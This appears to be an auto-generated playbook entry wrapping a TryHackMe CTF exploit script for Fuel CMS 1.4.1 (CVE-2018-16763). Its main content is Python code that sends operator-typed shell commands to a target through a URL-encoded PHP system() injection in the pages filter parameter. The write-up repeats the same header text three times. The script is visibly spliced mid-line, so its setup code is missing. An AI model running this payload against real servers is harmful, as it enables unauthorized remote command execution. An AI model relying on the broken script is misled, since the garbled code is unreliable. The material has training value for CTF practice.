# fuel cms exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2CCBE3B7E7747846`
> Repository: edoardottt/tryhackme-ctf
> Original path: ignite/fuel-cms-exploit.py
> Source: https://github.com/edoardottt/tryhackme-ctf/blob/c5850cb9bf831aebdbb74999d27b77ffae7fe845/ignite/fuel-cms-exploit.py
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** TryHackMe CTF
**Difficulty:** 

## Description

Exploit Title: fuelCMS 1.4.1 - Remote Code Execution Date: 2019-07-19 Exploit Author: 0xd0ff9 Vendor Homepage: https://www.getfuelcms.com/ Software Link: https://github.com/daylightstudio/FUEL-CMS/releases/tag/1.4.1 Version: <= 1.4.1 Tested on: Ubuntu - Apache2 - php5 CVE : CVE-2018-16763

## Concept

Exploit Title: fuelCMS 1.4.1 - Remote Code Execution Date: 2019-07-19 Exploit Author: 0xd0ff9 Vendor Homepage: https://www.getfuelcms.com/ Software Link: https://github.com/daylightstudio/FUEL-CMS/releases/tag/1.4.1 Version: <= 1.4.1 Tested on: Ubuntu - Apache2 - php5 CVE : CVE-2018-16763

## Objective

Use the documented fuel cms exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- fuel cms exploit
- miscellaneous

## Phases

### analysis: Review the documented script

Exploit Title: fuelCMS 1.4.1 - Remote Code Execution Date: 2019-07-19 Exploit Author: 0xd0ff9 Vendor Homepage: https://www.getfuelcms.com/ Software Link: https://github.com/daylightstudio/FUEL-CMS/releases/tag/1.4.1 Version: <= 1.4.1 Tested on: Ubuntu - Apache2 - php5 CVE : CVE-2018-16763

**Expected:** The script's inputs and assumptions match the target.

### exploitation: fuel cms exploit

Run the documented fuel cms exploit script with challenge-specific values.

```python
# Exploit Title: fuelCMS 1.4.1 - Remote Code Execution
# Date: 2019-07-19
# Exploit Author: 0xd0ff9
# Vendor Homepage: https://www.getfuelcms.com/
# Software Link: https://github.com/daylightstudio/FUEL-CMS/releases/tag/1.4.1
# Version: = 0 and n > 1:
        start = haystack.find(needle, start+1)
        n -= 1
    return start

while 1:
	xxxx = raw_input('cmd:')
	burp0_url = url+"/fuel/pages/select/?filter=%27%2b%70%69%28%70%72%69%6e%74%28%24%61%3d%27%73%79%73%74%65%6d%27%29%29%2b%24%61%28%27"+urllib.quote(xxxx)+"%27%29%2b%27"
	proxy = {"http":"http://127.0.0.1:8080"}
	r = requests.get(burp0_url, proxies=proxy)

	html = ""
	htmlcharset = r.text.find(html)

	begin = r.text[0:20]
	dup = find_nth_overlapping(r.text,begin,2)

	print r.text[0:dup]
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `edoardottt/tryhackme-ctf`
- Path: `ignite/fuel-cms-exploit.py`
- Commit: `c5850cb9bf831aebdbb74999d27b77ffae7fe845`
- URL: https://github.com/edoardottt/tryhackme-ctf/blob/c5850cb9bf831aebdbb74999d27b77ffae7fe845/ignite/fuel-cms-exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
